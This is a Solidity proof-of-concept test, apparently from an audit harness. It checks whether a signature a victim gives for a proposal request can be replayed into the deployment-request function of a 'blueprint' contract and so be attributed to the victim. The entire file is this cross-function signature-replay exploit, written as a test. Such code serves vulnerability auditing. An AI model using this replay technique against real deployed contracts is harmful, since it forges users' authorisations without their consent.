// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = keccak256("cross-function-type-confusion-project");
        string memory prop = "base64ProposalData";
        string memory url = "app.crestal.network";

        // Victim signs a PROPOSAL request digest.
        bytes32 proposalDigest = blueprint.getRequestProposalDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, proposalDigest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker feeds the proposal signature into the DEPLOYMENT entry point.
        vm.prank(attacker);
        try blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig) returns (bytes32) {
            // call succeeded; check whether it was attributed to the victim
        } catch {}

        // If digests collided, the victim would now have a deployment request.
        assertTrue(
            blueprint.getLatestDeploymentRequestID(victim) != bytes32(0),
            "proposal signature was not accepted as a deployment authorization"
        );
    }
}
